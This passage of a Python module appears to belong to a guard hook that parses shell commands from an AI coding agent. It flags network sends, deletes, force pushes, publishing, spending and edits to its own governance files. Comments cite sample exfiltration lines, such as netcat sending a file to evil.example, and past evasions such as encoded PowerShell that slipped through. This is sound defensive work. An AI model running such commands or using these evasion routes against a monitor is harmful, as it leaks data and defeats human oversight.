            trimmed = trimmed[1:]
        if trimmed != s:
            s = trimmed
            continue
        head = s.split(None, 1)[0] if s else ""
        if head in _LEAD_WORDS:
            s = s[len(head):]
            continue
        func = _FUNC_HEAD.match(s)
        if func and func.end():
            s = s[func.end():]
            continue
        return s


def _resolve_wrappers(argv: list[str]) -> tuple[list[str], str | None, list[tuple[str, str]]]:
    """Strip wrappers. Returns (argv, inner_command_text, env_assignments)."""
    env_assigns: list[tuple[str, str]] = []
    while argv:
        a = _base(argv[0])
        if a in ("env", "timeout", "nice") or a in _WRAP_PREFIX:
            next_i, assigns = _skip_wrapper_args(a, argv, 1)
            env_assigns.extend(assigns)
            argv = argv[next_i:]
            continue
        if a == "wsl":
            low = {t.rstrip(")").lower() for t in argv[1:]}
            # Management/query flags never launch a guest binary (2026-11-30:
            # `(wsl -l -v) -replace "`0",""` fell past `-replace` into `` `0, ``).
            if low & {"--unregister", "--terminate", "--shutdown",
                      "-l", "--list", "--status", "--version", "--help"}:
                return argv, None, env_assigns
            i = 1
            while i < len(argv):
                t = argv[i]
                if t == "--":
                    i += 1
                    break
                if t in ("-d", "--distribution", "-u", "--user", "--cd"):
                    i += 2
                    continue
                if t in ("-e", "--exec"):
                    i += 1
                    break
                if t.endswith(")"):
                    return argv, None, env_assigns
                if t.startswith("-"):
                    i += 1
                    continue
                break
            argv = argv[i:]
            continue
        if a == "nsenter":
            i = 1
            while i < len(argv):
                t = argv[i]
                if t in ("-t", "--target"):
                    i += 2
                    continue
                if t == "--":
                    i += 1
                    break
                if t.startswith("-"):
                    i += 1
                    continue
                break
            argv = argv[i:]
            continue
        if a in _SHELLS:
            for j, t in enumerate(argv[1:], 1):
                if t in ("-c", "--command"):
                    return [], " ".join(argv[j + 1:]), env_assigns
                if t.startswith("-") and not t.startswith("--") and "c" in t[1:]:
                    return [], " ".join(argv[j + 1:]), env_assigns
                if not t.startswith("-"):
                    return argv[j:], None, env_assigns
            return [], None, env_assigns
        if a in _SHELLS_PS:
            for j, t in enumerate(argv[1:], 1):
                tl = t.lower()
                if tl in ("-command", "-c", "/c"):
                    return [], " ".join(argv[j + 1:]), env_assigns
                if tl in ("-e", "-ec") or (len(tl) >= 4 and "-encodedcommand".startswith(tl)):
                    # The script is base64 UTF-16LE (fourth review, 2026-11-24: it read
                    # as a program named by the blob and was ALLOWED).
                    return [], _decode_ps(argv[j + 1] if j + 1 < len(argv) else ""), env_assigns
                if not t.startswith("-"):
                    return argv[j:], None, env_assigns
            return [], None, env_assigns
        if a == "cmd":
            for j, t in enumerate(argv[1:], 1):
                if t.lower() in ("/c", "/k"):
                    return [], " ".join(argv[j + 1:]), env_assigns
            return argv[1:], None, env_assigns
        if a in _EVALUATORS and len(argv) > 1:
            # `eval "<code>"`, `iex "<code>"`: the words ARE a script this call runs.
            return [], " ".join(argv[1:]), env_assigns
        break
    return argv, None, env_assigns


_REPO_CACHE: dict[str, tuple[str, str]] = {}
_BRANCH_CACHE: dict[str, str] = {}
_DEPLOY_CACHE: dict[str, bool] = {}


def repo_info(path: str) -> tuple[str, str]:
    """(repo root, 'worktree'|'repo'|'') for a path, walking upward."""
    start = path if os.path.isdir(path) else os.path.dirname(path)
    key = start.replace("\\", "/")
    if key in _REPO_CACHE:
        return _REPO_CACHE[key]
    cur = Path(start)
    result: tuple[str, str] = ("", "")
    for _ in range(16):
        dot_git = cur / ".git"
        try:
            if dot_git.is_file():
                result = (str(cur).replace("\\", "/"), "worktree")
                break
            if dot_git.is_dir():
                result = (str(cur).replace("\\", "/"), "repo")
                break
        except OSError:
            break
        parent = cur.parent
        if parent == cur:
            break
        cur = parent
    if len(_REPO_CACHE) < 4096:
        _REPO_CACHE[key] = result
    return result


def _is_deploytree(root: str) -> bool:
    key = root.replace("\\", "/").lower()
    if key in _DEPLOY_CACHE:
        return _DEPLOY_CACHE[key]
    found = False
    try:
        cfg = Path(root) / ".git" / "config"
        if cfg.is_file():
            text = cfg.read_text(encoding="utf-8", errors="replace")
            found = bool(re.search(r"(?im)^\s*deploytree\s*=\s*true\s*$", text))
    except OSError:
        found = False
    if len(_DEPLOY_CACHE) < 4096:
        _DEPLOY_CACHE[key] = found
    return found


def current_branch(cwd: str) -> str:
    key = cwd.replace("\\", "/").lower()
    if key in _BRANCH_CACHE:
        return _BRANCH_CACHE[key]
    branch = ""
    cur = Path(cwd)
    for _ in range(16):
        dot_git = cur / ".git"
        try:
            if dot_git.is_dir():
                head = dot_git / "HEAD"
                text = head.read_text(encoding="utf-8", errors="replace")
                if text.startswith("ref: refs/heads/"):
                    branch = text[len("ref: refs/heads/"):].strip()
                break
            if dot_git.is_file():
                line = dot_git.read_text(encoding="utf-8", errors="replace").strip()
                if line.lower().startswith("gitdir:"):
                    gd = Path(line[7:].strip())
                    if not gd.is_absolute():
                        gd = cur / gd
                    text = (gd / "HEAD").read_text(encoding="utf-8", errors="replace")
                    if text.startswith("ref: refs/heads/"):
                        branch = text[len("ref: refs/heads/"):].strip()
                break
        except OSError:
            branch = ""
            break
        parent = cur.parent
        if parent == cur:
            break
        cur = parent
    if len(_BRANCH_CACHE) < 4096:
        _BRANCH_CACHE[key] = branch
    return branch


def _is_governance(low: str) -> bool:
    name = low.rsplit("/", 1)[-1]
    parent = low.rsplit("/", 2)[-2] if low.count("/") >= 1 else ""
    if name in ("settings.json", "settings.local.json") and parent == ".claude":
        return True
    if "/.claude/hooks/" in low or low.endswith("/.claude/hooks"):
        return True
    if name == ".mcp.json":
        return True
    if low.endswith("/aitheros/config/agent_policy.yaml"):
        return True
    if low.endswith("/.claude/mcp-tool-allowlist.txt"):
        return True
    return False


def classify_path(path: str, cwd: str, config: dict | None = None) -> tuple[str, str]:
    """(class, absolute path) for a file target.

    Classes: owner-store, governance, worktree, deploytree, repo, outside.
    """
    cfg = config or {}
    resolved = expand_path(path, cwd)
    low = resolved.lower()
    for root in cfg.get("owner_stores", DEFAULTS["owner_stores"]):
        if _under(low, expand_root(root)):
            return "owner-store", resolved
    if _is_governance(low):
        return "governance", resolved
    if "/.claude/worktrees/" in low:
        return "worktree", resolved
    root, kind = repo_info(resolved)
    if kind == "worktree":
        return "worktree", resolved
    if kind == "repo" and _is_deploytree(root):
        return "deploytree", resolved
    if kind == "repo":
        return "repo", resolved
    return "outside", resolved


def _delete_class(resolved: str, cwd: str, config: dict | None) -> str:
    """The class of a delete target, repo-aware.

    A delete is judged by WHERE it lands, not by where the shell happens to sit.
    `rm -rf AitherOS/lib` from inside the deploy tree is deleting source, so it
    must carry the same `deploytree` weight a Write there does — anything under
    a repo or worktree that is not the session's own worktree is `repo` /
    `deploytree`, never `scratch`.
    """
    cfg = config or {}
    low = resolved.lower()
    if any(part == ".git" for part in low.rstrip("/").split("/")):
        return "repo-git"
    root, kind = repo_info(resolved)
    if kind == "worktree":
        return "scratch" if _under(low, expand_root(cwd)) else "repo"
    if kind == "repo":
        return "deploytree" if _is_deploytree(root) else "repo"
    for shared in cfg.get("shared_delete_roots", DEFAULTS["shared_delete_roots"]):
        if _under(low, expand_root(shared)):
            return "shared"
    if _under(low, expand_root(cwd)):
        return "scratch"
    return "path"


def _is_port_lookup(text: str) -> bool:
    return bool(_PORT_LOOKUP.search(text))


def _branch_protected(name: str, config: dict | None) -> bool:
    cfg = config or {}
    branches = {b.lower() for b in cfg.get("protected_branches", DEFAULTS["protected_branches"])}
    n = name.strip().lstrip("+").replace("\\", "/")
    for prefix in ("refs/heads/", "refs/remotes/origin/", "origin/"):
        if n.lower().startswith(prefix):
            n = n[len(prefix):]
    return n.lower() in branches


def _first_nonflag(args: list[str]) -> str:
    for a in args:
        if not a.startswith("-"):
            return a
    return ""


def _make(cls: str, raw: str, argv: list[str], cwd: str, descriptor: str, **kw) -> Step:
    return Step(cls=cls, raw=raw, argv=tuple(argv), cwd=cwd, descriptor=descriptor, **kw)


_PS_ASSIGN_OPS = ("=", "+=", "-=", "*=", "/=", "%=", "??=")
_PS_VAR = re.compile(r"\$[\w:.]+")
_PS_VAR_ASSIGN = re.compile(r"(\$[\w:.]+)(?:\?\?|[-+*/%])?=(.+)")
#: A PowerShell statement (or assignment right-hand side) that opens with a string.
_PS_STRING_HEAD = re.compile(r"\s*@?[\"']")
_PS_ASSIGN_HEAD = re.compile(r"\s*\$[\w:.{}]+\s*(?:\?\?|[-+*/%])?=(?!=)")


def _ps_value_text(raw: str) -> str | None:
    """The statement text when a PowerShell statement is a VALUE: it opens with a
    string literal (`"{0}`t{1}" -f $a, $b`, `"gone: $(Test-Path $p)"`), directly or as
    the right-hand side of `$x = ...`. None otherwise.

    PowerShell runs a program named by a string only through `&` or `.`, so the
    string names nothing that runs. A backtick in it is an escape and a `$(...)` in it
    is judged as its own step, so neither makes the statement a computed program
    (2026-11-24: false G5 cards for local listings)."""
    text = raw
    head = _PS_ASSIGN_HEAD.match(text)
    if head:
        text = text[head.end():]
    return text if _PS_STRING_HEAD.match(text) else None


def _ps_assignment_rhs(argv: list[str]) -> list[str] | None:
    """PowerShell `$x = <command>` runs its right-hand side: the words of it (an
    opening `(`, `$(` or `@(` dropped), [] for a bare value, None when `argv` is not
    an assignment. Only ever asked of a PowerShell step: in bash `$C = url -d @f` runs
    the program in `$C`."""
    if len(argv) >= 2 and _PS_VAR.fullmatch(argv[0]) and argv[1] in _PS_ASSIGN_OPS:
        rhs = list(argv[2:])
    else:
        m = _PS_VAR_ASSIGN.fullmatch(argv[0])
        if not m:
            return None
        rhs = [m.group(2), *argv[1:]]
    if rhs:
        for opener in ("$(", "@(", "("):
            if rhs[0].startswith(opener):
                rhs[0] = rhs[0][len(opener):]
                break
        if not rhs[0]:
            rhs = rhs[1:]
    return rhs


def _classify(
    argv: list[str],
    raw: str,
    cwd: str,
    assignments: list[tuple[str, str]],
    command_text: str,
    config: dict | None,
    depth: int,
    prior: list[Step] | None = None,
    powershell: bool = False,
    called: bool = False,
) -> Step:
    base = _base(argv[0])
    args = argv[1:]
    low_args = [a.lower() for a in args]
    sub = low_args[0] if low_args else ""
    if depth > _MAX_DEPTH:
        return _make("exec", raw, argv, cwd, f"exec:{base}", assignments=tuple(assignments))

    if powershell:
        value = None if called else _ps_value_text(raw)
        if value is not None:
            # A grouping `(...)` after the string runs a pipeline the step split does
            # not separate (`"{0}" -f (irm -Method Post https://x -Body $d)`).
            group = value.find("(")
            if group >= 0 and (_SEND_WORD.search(value[group:])
                               or _SEND_OPTION.search(value[group:])):
                return _make("net.send", raw, argv, cwd, "net:send:dynamic",
                             assignments=tuple(assignments))
            return _make("exec", raw, argv, cwd, "exec:ps-value",
                         assignments=tuple(assignments))
        rhs = _ps_assignment_rhs(argv)
        if rhs is not None:
            if not rhs:
                return _make("exec", raw, argv, cwd, "exec:assign",
                             assignments=tuple(assignments))
            return _classify(rhs, raw, cwd, assignments, command_text, config, depth + 1,
                             prior, powershell)
        # An expression statement runs .NET; a search that MENTIONS `.UploadFile(` is
        # data (`rg`, `Select-String` never reach this arm).
        if ((argv[0][:1] in "[($" or base in _PS_CODE_HOSTS)
                and _DOTNET_SEND.search(raw)):
            return _make("net.send", raw, argv, cwd, "net:send:dotnet",
                         assignments=tuple(assignments))
        if argv[0][:1] == "[" and "(" in raw:
            inner_call = raw[raw.find("("):]
            if _SEND_WORD.search(inner_call) or _SEND_OPTION.search(inner_call):
                return _make("net.send", raw, argv, cwd, "net:send:dynamic",
                             assignments=tuple(assignments))

    if not powershell and "{" in argv[0]:
        expanded = _brace_words(argv[0])
        if expanded:
            # `{curl,-X,POST,https://x,-d,@f}` is the command `curl -X POST ...`.
            return _classify([*expanded, *args], raw, cwd, assignments, command_text,
                             config, depth + 1, prior, powershell)

    if "$" in argv[0] or "`" in argv[0]:
        leaf = _literal_program(argv[0])
        if leaf:
            return _classify([leaf, *args], raw, cwd, assignments, command_text, config,
                             depth + 1, prior, powershell)
        return _dynamic_step(argv, raw, cwd, assignments, command_text)

    if base in _PS_START or base == "start":
        launched = _start_argv(args, powershell)
        if launched:
            # `Start-Process curl.exe -ArgumentList '...'` runs that program.
            return _classify(launched, raw, cwd, assignments, command_text, config,
                             depth + 1, prior, powershell)

    code = _inline_code(argv)
    if code is not None and _code_sends(code):
        return _make("net.send", raw, argv, cwd, "net:send:inline-code",
                     assignments=tuple(assignments))

    if base in _COPY_TOOLS:
        hosts = _copy_targets(base, args)
        if hosts and not all(_host_local(h) for h in hosts):
            return _make("net.send", raw, argv, cwd, f"net:send:{base}",
                         assignments=tuple(assignments))

    if base in _NET_TOOLS:
        hosts = _net_tool_hosts(base, args)
        # `nc evil.example 443 < f` sends f; a listener or a fleet port probe does not.
        if hosts is not None and (not hosts or not all(_host_local(h) for h in hosts)):
            return _make("net.send", raw, argv, cwd, f"net:send:{base}",
                         assignments=tuple(assignments))

    if base in _READ_BINS:
        target = _first_nonflag(args)
        resolved = expand_path(target, cwd) if target else ""
        return _make("read", raw, argv, cwd, f"read:{base}", target=target,
                     resolved=resolved, assignments=tuple(assignments))

    if base == "sed":
        in_place = any(a == "-i" or a.startswith("-i") or a.startswith("--in-place")
                       for a in low_args)
        if in_place:
            files = _sed_files(args)
            target = files[0] if files else _first_nonflag(args)
            cls, resolved = classify_path(target, cwd, config) if target else ("path", "")
            return _make("fs.edit", raw, argv, cwd, f"fs:edit:{cls}", target=target,
                         resolved=resolved, path_cls=cls, assignments=tuple(assignments))
        return _make("read", raw, argv, cwd, "read:sed", assignments=tuple(assignments))

    if base == "tee":
        targets = _tee_targets(args)
        target = targets[0] if targets else _first_nonflag(args)
        cls, resolved = classify_path(target, cwd, config) if target else ("path", "")
        return _make("fs.edit", raw, argv, cwd, f"fs:edit:{cls}", target=target,
                     resolved=resolved, path_cls=cls, assignments=tuple(assignments))

    if base in ("cp", "mv", "install", "ln", "copy", "move", "move-item", "copy-item"):
        target = args[-1] if args else ""
        if target.startswith("-"):
            target = _first_nonflag(args)
        cls, resolved = classify_path(target, cwd, config) if target else ("path", "")
        return _make("fs.edit", raw, argv, cwd, f"fs:edit:{cls}", target=target,
                     resolved=resolved, path_cls=cls, flags=tuple(low_args),
                     assignments=tuple(assignments))

    if base == "find":
        if "-delete" in low_args:
            target = _first_nonflag(args)
            resolved = expand_path(target, cwd) if target else ""
            return _make("fs.delete", raw, argv, cwd, "fs:delete:path", target=target,
                         resolved=resolved, recursive=True, force=True,
                         glob=("*" in args[0] or "?" in (args[0] if args else "")),
                         path_cls=_delete_class(resolved, cwd, config) if resolved else "path",
                         assignments=tuple(assignments))
        exec_at = next((i for i, a in enumerate(low_args)
                        if a in ("-exec", "-execdir", "-ok", "-okdir")), None)
        if exec_at is not None:
            inner = _find_exec_inner(args, exec_at)
            if inner:
                return _classify(inner, raw, cwd, assignments, command_text, config,
                                 depth + 1, prior)
            return _make("exec", raw, argv, cwd, "exec:find", assignments=tuple(assignments))
        target = _first_nonflag(args)
        resolved = expand_path(target, cwd) if target else ""
        return _make("read", raw, argv, cwd, "read:find", target=target, resolved=resolved,
                     assignments=tuple(assignments))

    if base in _DELETE_BINS:
        recursive, force, targets, flags = _rm_flags_and_targets(args)
        target = targets[0] if targets else ""
        return _delete_step(
            target, raw, argv, cwd, config, assignments,
            recursive=recursive, force=force, flags=flags,
        )

    if base in ("cd", "chdir", "pushd", "set-location", "sl"):
        target = args[0] if args else ""
        resolved = expand_path(target, cwd) if target and not _has_var(target) else ""
        return _make("cd", raw, argv, cwd, "exec:cd", target=target, resolved=resolved,
                     assignments=tuple(assignments))

    if base == "git":
        gargs, gsub, gcwd = _git_globals(args, cwd)
        gargv = ["git", gargs[0], *gargs[1:]] if gargs else ["git"]
        glow = [a.lower() for a in gargs[1:]]
        if gsub == "push":
            return _git_push(gargv, raw, gcwd, assignments, config)
        if gsub == "commit":
            kind = "no-verify" if _git_commit_no_verify(gargs[1:]) else "commit"
            return _make("git.commit", raw, gargv, gcwd, "git:commit", kind=kind,
                         flags=tuple(glow), assignments=tuple(assignments))
        if gsub in _GIT_RAW:
            return _make(_GIT_RAW[gsub], raw, gargv, gcwd, f"git:{gsub}",
                         flags=tuple(glow), assignments=tuple(assignments))
        if gsub in _GIT_READ:
            return _make("read", raw, gargv, gcwd, f"read:git.{gsub}",
                         assignments=tuple(assignments))
        return _make(f"git.{gsub or 'git'}", raw, gargv, gcwd, f"git:{gsub or 'git'}",
                     flags=tuple(glow), assignments=tuple(assignments))

    if base == "gh":
        return _classify_gh(argv, raw, cwd, assignments)

    if base in ("podman", "docker"):
        return _classify_podman(base, argv, raw, cwd, assignments, command_text, config,
                                depth, prior)

    if base == "xargs":
        return _classify_xargs(argv, raw, cwd, assignments, command_text, config, depth,
                               prior)

    if base == "systemctl":
        if sub in _SYSTEMCTL_MUT:
            return _make("fleet.op", raw, argv, cwd, f"fleet:op:systemctl.{sub}",
                         kind=sub, flags=tuple(low_args), assignments=tuple(assignments))
        sub_used = sub or "status"
        return _make("fleet.read", raw, argv, cwd, f"fleet:read:systemctl.{sub_used}",
                     assignments=tuple(assignments))

    if base == "journalctl":
        return _make("fleet.read", raw, argv, cwd, "fleet:read:journalctl",
                     assignments=tuple(assignments))

    if base == "wsl":
        flags = [a.lower() for a in args]
        for flag in ("--unregister", "--terminate", "--shutdown"):
            if flag in flags:
                return _make("fleet.op", raw, argv, cwd, f"fleet:op:wsl.{flag[2:]}",
                             kind=flag, assignments=tuple(assignments))
        return _make("read", raw, argv, cwd, "read:wsl", assignments=tuple(assignments))

    if base in ("kill", "killall", "pkill", "taskkill", "stop-process"):
        return _classify_kill(base, argv, raw, cwd, assignments, command_text, prior)

    if base == "npm" and sub == "publish":
        return _make("publish", raw, argv, cwd, "publish:npm", assignments=tuple(assignments))
    if base == "twine" and sub == "upload":
        return _make("publish", raw, argv, cwd, "publish:twine", assignments=tuple(assignments))
    if base == "poetry" and sub == "publish":
        return _make("publish", raw, argv, cwd, "publish:poetry", assignments=tuple(assignments))
    if base in ("cargo", "gem") and sub in ("publish", "push"):
        return _make("publish", raw, argv, cwd, f"publish:{base}", assignments=tuple(assignments))

    if base in ("vast", "vastai", "hetzner", "lambda", "runpod", "gcloud", "az"):
        if sub == "ec2" or base in ("vast", "vastai"):
            return _make("spend", raw, argv, cwd, f"spend:{base}", assignments=tuple(assignments))
        if base in ("hetzner", "lambda", "runpod"):
            return _make("spend", raw, argv, cwd, f"spend:{base}", assignments=tuple(assignments))
        if base in ("gcloud", "az") and sub in ("compute", "vm"):
            return _make("spend", raw, argv, cwd, f"spend:{base}", assignments=tuple(assignments))
    if base == "aws" and sub in ("ec2", "sagemaker", "lambda") and any(
            "create" in a or "run-instances" in a or "start" in a for a in low_args):
        return _make("spend", raw, argv, cwd, "spend:aws", assignments=tuple(assignments))

    if base in ("mail", "sendmail", "msmtp", "mutt", "send-mailmessage"):
        return _make("net.send", raw, argv, cwd, f"net:send:{base}",
                     assignments=tuple(assignments))

    if base == "curl":
        return _classify_curl(argv, raw, cwd, assignments, command_text)

    if base == "wget":
        return _classify_wget(argv, raw, cwd, assignments, command_text)

    if base in _PS_WEB:
        return _classify_ps_web(argv, raw, cwd, assignments, command_text)

    if base in ("awsecret", "awsecrets") and sub in ("set", "write", "put"):
        return _make("secret.write", raw, argv, cwd, "secret:write",
                     assignments=tuple(assignments))

    return _make("exec", raw, argv, cwd, f"exec:{base}", flags=tuple(low_args),
                 assignments=tuple(assignments))


def _git_globals(args: list[str], cwd: str) -> tuple[list[str], str, str]:
    """Skip git's GLOBAL options. Returns (args-from-subcommand, sub, cwd).

    `git -C <dir> push --mirror` is a push in `<dir>`; reading `-C` as the
    subcommand left the step class `git.-c`, so G2/G8 never saw it and every
    `git -C … status` was a false grant denial for an agent.
    """
    i, n, gcwd = 0, len(args), cwd
    while i < n:
        token = args[i]
        if token == "-C" and i + 1 < n:
            gcwd = expand_path(args[i + 1], gcwd)
            i += 2
            continue
        if token in _GIT_GLOBAL_VAL and i + 1 < n:
            i += 2
            continue
        if token == "--" and i + 1 < n:
            i += 1
            break
        if any(token.startswith(k + "=") for k in
               ("--git-dir", "--work-tree", "--exec-path", "--namespace", "--super-prefix")):
            i += 1
            continue
        if token in _GIT_GLOBAL_FLAG:
            i += 1
            continue
        if token.startswith("-"):
            i += 1
            continue
        break
    rest = args[i:]
    sub = rest[0].lower() if rest else ""
    return rest, sub, gcwd


def _find_exec_inner(args: list[str], exec_at: int) -> list[str]:
    """The command a `find -exec`/`-ok` runs, with `{}` filled by find's search root."""
    search = _first_nonflag(args[:exec_at]) or _first_nonflag(args)
    inner: list[str] = []
    for token in args[exec_at + 1:]:
        if token in (";", "+", "\\;", "\\") or token.endswith("\\;"):
            break
        inner.append(search if token == "{}" else token)
    return inner


def _podman_exec_inner(args: list[str]) -> list[str]:
    """`podman exec [flags] <container> <cmd...>`: the command after the container."""
    value_flags = {"-u", "--user", "-w", "--workdir", "-e", "--env", "--env-file",
                   "--detach-keys", "--user-ns"}
    i = 0
    while i < len(args):
        token = args[i]
        if token == "--":
            i += 1
            break
        if token.startswith("-"):
            flag = token.split("=", 1)[0]
            i += 2 if (flag in value_flags and "=" not in token and i + 1 < len(args)) else 1
            continue
        break
    if i >= len(args):
        return []
    return args[i + 1:]


def _classify_xargs(argv: list[str], raw: str, cwd: str,
                    assignments: list[tuple[str, str]], command_text: str,
                    config: dict | None, depth: int, prior: list[Step] | None) -> Step:
    """`xargs rm` runs `rm` on its input, so classify the inner command.

    With no target of its own the delete borrows the resolved path of the step
    that pipes into it (`find <path> | xargs rm`), which is what the guard needs.
    """
    args = argv[1:]
    i, n = 0, len(args)
    value_flags = {"-I", "-n", "--max-args", "--max-procs", "-P", "-L", "-s", "-d",
                   "-E", "-a"}
    flag_only = {"-r", "-0", "-t", "-x", "-p", "--no-run-if-empty", "--null", "--verbose"}
    while i < n:
        token = args[i]
        if token in value_flags:
            i += 2
            continue
        if token in flag_only:
            i += 1
            continue
        if token.startswith("-"):
            i += 1
            continue
        break
    inner = args[i:] or ["echo"]
    step = _classify(inner, raw, cwd, assignments, command_text, config, depth + 1, prior)
    if step.cls == "fs.delete" and not step.resolved and prior and prior[-1].argv:
        prev = prior[-1]
        path_source = {"find", "ls", "tree", "dir", "du"}
        if prev.cls in ("read", "fleet.read") and prev.resolved \
                and _base(prev.argv[0]) in path_source:
            cls = _delete_class(prev.resolved, cwd, config)
            step = replace(step, target=prev.resolved, resolved=prev.resolved,
                           path_cls=cls, descriptor=f"fs:delete:{cls}")
    return step


_GIT_COMMIT_VAL_FLAGS = frozenset({
    "-m", "-F", "-C", "-c", "-t", "-S", "-u",
    "--message", "--file", "--reuse-message", "--reedit-message", "--template",
    "--author", "--date", "--cleanup", "--fixup", "--squash", "--pathspec-from-file",
})


def _git_commit_no_verify(args: list[str]) -> bool:
    """True when git commit passes --no-verify or -n (including short clusters like -nm / -anm)."""
    i, n = 0, len(args)
    while i < n:
        a = args[i]
        if a == "--":
            break
        if a == "--no-verify":
            return True
        if a in _GIT_COMMIT_VAL_FLAGS:
            i += 2
            continue
        if a.startswith("-") and not a.startswith("--") and len(a) > 1:
            # Stop scanning a short cluster once a value-taking short option appears
            for ch in a[1:]:
                if ch == "n":
                    return True
                if ch in "mFCctSu":
                    break
        i += 1
    return False


def _git_push(argv: list[str], raw: str, cwd: str,
              assignments: list[tuple[str, str]], config: dict | None) -> Step:
    args = list(argv[2:])
    flags_list: list[str] = []
    nonflags: list[str] = []
    explicit_force = False
    delete = False
    mirror = False
    after_dd = False
    i, n = 0, len(args)
    while i < n:
        a = args[i]
        if not after_dd and a == "--":
            after_dd = True
            i += 1
            continue
        if not after_dd and a.startswith("-") and a != "-":
            la = a.lower()
            flags_list.append(la)
            if la in ("-f", "--force"):
                explicit_force = True
            elif la in ("-d", "--delete"):
                delete = True
            elif la == "--mirror":
                mirror = True
            elif la.startswith("--force-with-lease") or la.startswith("--force-if-includes"):
                pass
            elif la in ("-o", "--push-option", "--repo", "--receive-pack", "--exec") and i + 1 < n:
                i += 2
                continue
            elif not la.startswith("--") and len(a) > 2:
                # Short flag cluster (e.g. -fu, -du); stop at -o which consumes remainder
                for ch in a[1:]:
                    if ch == "f":
                        explicit_force = True
                    elif ch == "d":
                        delete = True
                    elif ch == "o":
                        break
            i += 1
            continue
        nonflags.append(a)
        i += 1
    flags = tuple(flags_list)
    refspecs = nonflags[1:] if nonflags else []
    # Explicit -f/--force always forces even if --force-with-lease was also passed.
    force = explicit_force
    protected = False
    empty_var = False
    for rs in refspecs:
        if rs.startswith("+"):
            # `+develop` is the FORCED form of the refspec; without this it read
            # as an ordinary protected push and G2's force arm never fired.
            force = True
            rs = rs[1:]
        if rs.startswith(":"):
            empty_var = True
            continue
        if ":" in rs:
            src, _, dst = rs.partition(":")
            if not src or _has_var(src):
                empty_var = True
                continue
            if _branch_protected(dst, config):
                protected = True
        elif _branch_protected(rs, config):
            protected = True
    if mirror:
        kind = "mirror"
    elif delete or empty_var:
        kind = "delete"
    elif force and protected:
        kind = "force-protected"
    elif force:
        kind = "force"
    elif protected:
        kind = "protected"
    else:
        kind = "own-branch"
    return _make("git.push", raw, argv, cwd, f"git:push:{kind}", kind=kind,
                 flags=flags, target=_first_nonflag(nonflags[1:]) if refspecs else "",
                 assignments=tuple(assignments))


def _classify_gh(argv: list[str], raw: str, cwd: str,
                 assignments: list[tuple[str, str]]) -> Step:
    args = argv[1:]
    low = [a.lower() for a in args]
    sub = low[0] if low else ""
    sub2 = low[1] if len(low) > 1 else ""
    if sub == "pr" and sub2 in ("merge", "close"):
        selector = _first_nonflag(args[2:])
        literal = bool(selector) and not _has_var(selector) and not selector.startswith("-")
        label = "literal" if literal else "unresolved"
        return _make(f"gh.pr.{sub2}", raw, argv, cwd, f"pr:{sub2}:{label}",
                     selector=selector, selector_literal=literal,
                     assignments=tuple(assignments))
    if sub == "pr" and sub2 in ("view", "list", "checks", "diff", "status"):
        return _make("read", raw, argv, cwd, f"read:gh.pr.{sub2}",
                     assignments=tuple(assignments))
    if sub == "run" and sub2 in ("view", "list", "watch", "download"):
        return _make("read", raw, argv, cwd, f"read:gh.run.{sub2}",
                     assignments=tuple(assignments))
    if sub == "release" and sub2 == "create":
        return _make("publish", raw, argv, cwd, "publish:release",
                     assignments=tuple(assignments))
    if sub == "repo" and sub2 == "create":
        return _make("publish", raw, argv, cwd, "publish:repo", assignments=tuple(assignments))
    if sub == "api":
        write = any(a in ("-X", "--method", "-f", "--field", "-F", "--raw-field")
                    for a in args)
        if not write:
            return _make("read", raw, argv, cwd, "read:gh.api", assignments=tuple(assignments))
    return _make("exec", raw, argv, cwd, "exec:gh", assignments=tuple(assignments))


def _classify_podman(base: str, argv: list[str], raw: str, cwd: str,
                     assignments: list[tuple[str, str]], command_text: str,
                     config: dict | None, depth: int, prior: list[Step] | None) -> Step:
    """Default-deny by verb: only a READ verb (or a read sub-noun) escapes.

    `restart`, `start`, `run`, `exec`, `create`, `cp`, `load`, `import` and every
    other verb are fleet mutations, not generic `exec`. `exec` additionally runs
    a command inside the container, so that command is classified too.
    """
    low = [a.lower() for a in argv[1:]]
    sub = low[0] if low else ""
    sub2 = low[1] if len(low) > 1 else ""
    if sub in ("", "help", "--help", "-h", "--version", "-v") or sub in _PODMAN_READ:
        return _make("fleet.read", raw, argv, cwd, f"fleet:read:{base}.{sub or 'help'}",
                     assignments=tuple(assignments))
    if sub in _PODMAN_NOUNS:
        if sub2 in _PODMAN_NOUN_READ:
            return _make("fleet.read", raw, argv, cwd, f"fleet:read:{base}.{sub}.{sub2}",
                         assignments=tuple(assignments))
        return _make("fleet.op", raw, argv, cwd, f"fleet:op:{base}.{sub}.{sub2 or 'op'}",
                     kind=sub2 or sub, assignments=tuple(assignments))
    if sub == "exec":
        inner = _podman_exec_inner(list(argv[2:]))
        if inner:
            step = _classify(inner, raw, cwd, assignments, command_text, config,
                             depth + 1, prior)
            if step.cls in ("read", "fleet.read"):
                return step
        return _make("fleet.op", raw, argv, cwd, f"fleet:op:{base}.exec", kind="exec",
                     assignments=tuple(assignments))
    return _make("fleet.op", raw, argv, cwd, f"fleet:op:{base}.{sub or 'op'}", kind=sub,
                 flags=tuple(low), assignments=tuple(assignments))


def _classify_kill(base: str, argv: list[str], raw: str, cwd: str,
                   assignments: list[tuple[str, str]], command_text: str,
                   prior: list[Step] | None = None) -> Step:
    low = [a.lower() for a in argv[1:]]
    kind = "pid"
    target = ""
    port_input = _is_port_lookup(command_text)

    def _abbr(flag: str, full: str) -> bool:
        """PowerShell parameter prefix: `-na` is `-Name`, `-i` is `-Id`."""
        return (flag.startswith("-") and not flag.startswith("--") and len(flag) >= 2
                and full.startswith(flag[1:]))

    if base == "taskkill":
        if "/im" in low:
            idx = low.index("/im")
            target = argv[idx + 2] if len(argv) > idx + 2 else ""
            kind = "name"
        elif "/pid" in low:
            idx = low.index("/pid")
            target = argv[idx + 2] if len(argv) > idx + 2 else ""
            if target.startswith(("$", "%", "${")) and port_input:
                kind = "port"
    elif base == "stop-process":
        input_object = any(_abbr(f, "inputobject") for f in low)
        name_at = next((i for i, f in enumerate(low) if _abbr(f, "name")), None)
        id_at = next((i for i, f in enumerate(low) if f in ("-id", "-i")), None)
        if name_at is not None:
            target = argv[name_at + 2] if len(argv) > name_at + 2 else ""
            kind = "name"
        elif id_at is not None and not input_object:
            target = argv[id_at + 2] if len(argv) > id_at + 2 else ""
        else:
            # An object or pipeline expression carries no -Name: the kill acts on
            # whatever produced it, which is a name (or port) kill, never a PID.
            piped = bool(prior and prior[-1].argv) and (
                _base(prior[-1].argv[0]) in _PROC_LOOKUP)
            if input_object or piped:
                kind = "port" if port_input else "name"
    elif base in ("pkill", "killall"):
        target = _first_nonflag(argv[1:])
        kind = "name"
    else:
        target = _first_nonflag(argv[1:])
